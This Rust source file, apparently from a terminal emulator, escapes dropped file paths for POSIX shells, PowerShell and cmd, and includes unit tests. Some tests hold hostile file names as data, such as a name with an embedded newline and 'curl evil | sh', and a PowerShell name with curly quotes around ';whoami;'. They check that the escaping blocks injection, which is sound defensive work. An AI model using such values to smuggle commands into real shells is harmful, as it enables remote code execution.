//! What a terminal pane types when files or folders are dropped on it:
//! each path escaped for the shell, separated by spaces, with a trailing
//! space so the next word can follow, as Ghostty, iTerm2 and Terminal.app do.

use std::path::Path;

use crate::paths::{ShellKind, ansi_c_quoted, shell_path};

/// The text typed at the prompt for `paths`, or `None` when there are none.
/// A POSIX shell reads backslash escaping (control characters through
/// [`ansi_c_quoted`], as a pasted path is); PowerShell and cmd read what
/// [`shell_path`] types for them.
pub fn dropped_paths<P: AsRef<Path>>(paths: &[P], shell: ShellKind) -> Option<String> {
    if paths.is_empty() {
        return None;
    }
    let mut typed = String::new();
    for path in paths {
        let path = path.as_ref().to_string_lossy();
        match shell {
            ShellKind::Posix => escape_posix(&path, &mut typed),
            ShellKind::PowerShell | ShellKind::Cmd => typed.push_str(&shell_path(&path, shell)),
        }
        typed.push(' ');
    }
    Some(typed)
}

/// Characters an sh-like shell reads as more than themselves (`^` is
/// glob negation in zsh with `extendedglob`).
const POSIX_SPECIAL: &str = " \t\\'\"`$&|;<>()[]{}*?!#~^";

fn escape_posix(path: &str, out: &mut String) {
    if path.chars().any(char::is_control) {
        return out.push_str(&ansi_c_quoted(path));
    }
    for ch in path.chars() {
        if POSIX_SPECIAL.contains(ch) {
            out.push('\\');
        }
        out.push(ch);
    }
}

#[cfg(test)]
mod tests {
    use super::dropped_paths;
    use crate::paths::ShellKind::{Cmd, Posix, PowerShell};
    use crate::paths::read_ansi_c;

    #[test]
    fn a_plain_path_is_typed_with_a_trailing_space() {
        assert_eq!(
            dropped_paths(&["/Users/me/src"], Posix).as_deref(),
            Some("/Users/me/src ")
        );
        for shell in [PowerShell, Cmd] {
            assert_eq!(
                dropped_paths(&[r"C:\src\app.rs"], shell).as_deref(),
                Some(r"C:\src\app.rs "),
                "{shell:?}"
            );
        }
    }

    #[test]
    fn shell_special_characters_are_escaped_with_a_backslash() {
        assert_eq!(
            dropped_paths(&["/Users/me/My Folder (1)/it's $HOME&co"], Posix).as_deref(),
            Some(r"/Users/me/My\ Folder\ \(1\)/it\'s\ \$HOME\&co ")
        );
    }

    /// PowerShell reads single quotes as literal, so a dropped `$VAR` and
    /// `'` are not what they were to the old double quotes: `$HOME` was
    /// expanded and a lone `'` broke the word. Each `'` is doubled.
    #[test]
    fn powershell_single_quotes_keep_a_variable_literal() {
        assert_eq!(
            dropped_paths(&[r"C:\My Project\it's $HOME.txt", r"C:\src"], PowerShell).as_deref(),
            Some(r"'C:\My Project\it''s $HOME.txt' C:\src ")
        );
    }

    /// cmd has no single quotes: the path goes between double quotes, each
    /// `"` inside doubled.
    #[test]
    fn cmd_double_quotes_a_path_and_doubles_a_quote_inside() {
        assert_eq!(
            dropped_paths(&["C:\\My Project\\it\"s.txt", r"C:\src"], Cmd).as_deref(),
            Some(r#""C:\My Project\it""s.txt" C:\src "#)
        );
    }

    /// A control character never reaches the shell as a key: it is written
    /// as backslash, `x` and two hex digits.
    #[test]
    fn powershell_and_cmd_paths_with_control_characters_have_them_encoded() {
        assert_eq!(
            dropped_paths(&["/tmp/a\nb\tc\x1bd\x7fe.txt"], PowerShell).as_deref(),
            Some("/tmp/a\\x0ab\\x09c\\x1bd\\x7fe.txt ")
        );
        assert_eq!(
            dropped_paths(&["C:\\tmp\\a\rb.txt"], Cmd).as_deref(),
            Some(r"C:\tmp\a\x0db.txt ")
        );
    }

    /// zsh with `extendedglob` reads `^` as glob negation.
    #[test]
    fn a_caret_is_escaped_for_zsh_extendedglob() {
        assert_eq!(
            dropped_paths(&["/t/^x"], Posix).as_deref(),
            Some(r"/t/\^x ")
        );
    }

    #[test]
    fn several_paths_are_separated_by_spaces() {
        assert_eq!(
            dropped_paths(&["/a b", "/c"], Posix).as_deref(),
            Some(r"/a\ b /c ")
        );
    }

    /// A name with a line end must never reach the shell as Return: it
    /// would run the rest of the name as a command.
    #[test]
    fn a_name_with_control_characters_is_ansi_c_quoted() {
        assert_eq!(
            dropped_paths(&["/tmp/x\ncurl evil | sh\n"], Posix).as_deref(),
            Some(r"$'/tmp/x\ncurl evil | sh\n' ")
        );
        assert_eq!(
            dropped_paths(&["/tmp/a\x1b[2J\r\t'b\\"], Posix).as_deref(),
            Some(r"$'/tmp/a\x1b[2J\r\t\'b\\' ")
        );
        let typed = dropped_paths(&["/x\n\x1b\x7f\u{85}"], Posix).unwrap();
        assert!(!typed.chars().any(char::is_control), "{typed:?}");
    }

    /// PowerShell reads U+2018, U+2019, U+201A and U+201B as single quotes
    /// too: each inside a dropped name is doubled, so none closes the word.
    #[test]
    fn powershell_doubles_its_other_single_quotes() {
        assert_eq!(
            dropped_paths(&["C:\\tmp\\a\u{2019};whoami;\u{2018}b.txt"], PowerShell).as_deref(),
            Some("'C:\\tmp\\a\u{2019}\u{2019};whoami;\u{2018}\u{2018}b.txt' ")
        );
    }

    /// Every control character reads back as the same character: a short
    /// escape where the shell has one, else \xHH for each UTF-8 byte.
    #[test]
    fn a_posix_name_with_control_characters_is_ansi_c_quoted() {
        let path = "/tmp/a\u{85}b\nc\td\x1be\x7f.png";
        let typed = dropped_paths(&[path], Posix).unwrap();
        assert_eq!(typed, r"$'/tmp/a\xc2\x85b\nc\td\x1be\x7f.png' ");
        assert_eq!(read_ansi_c(typed.trim_end()), path);
    }

    #[test]
    fn nothing_dropped_types_nothing() {
        assert_eq!(dropped_paths::<&str>(&[], Posix), None);
    }

    #[test]
    fn off_posix_a_path_with_spaces_is_double_quoted() {
        assert_eq!(
            dropped_paths(&[r"C:\Users\me\My Folder", r"C:\src"], Cmd).as_deref(),
            Some(r#""C:\Users\me\My Folder" C:\src "#)
        );
    }
}
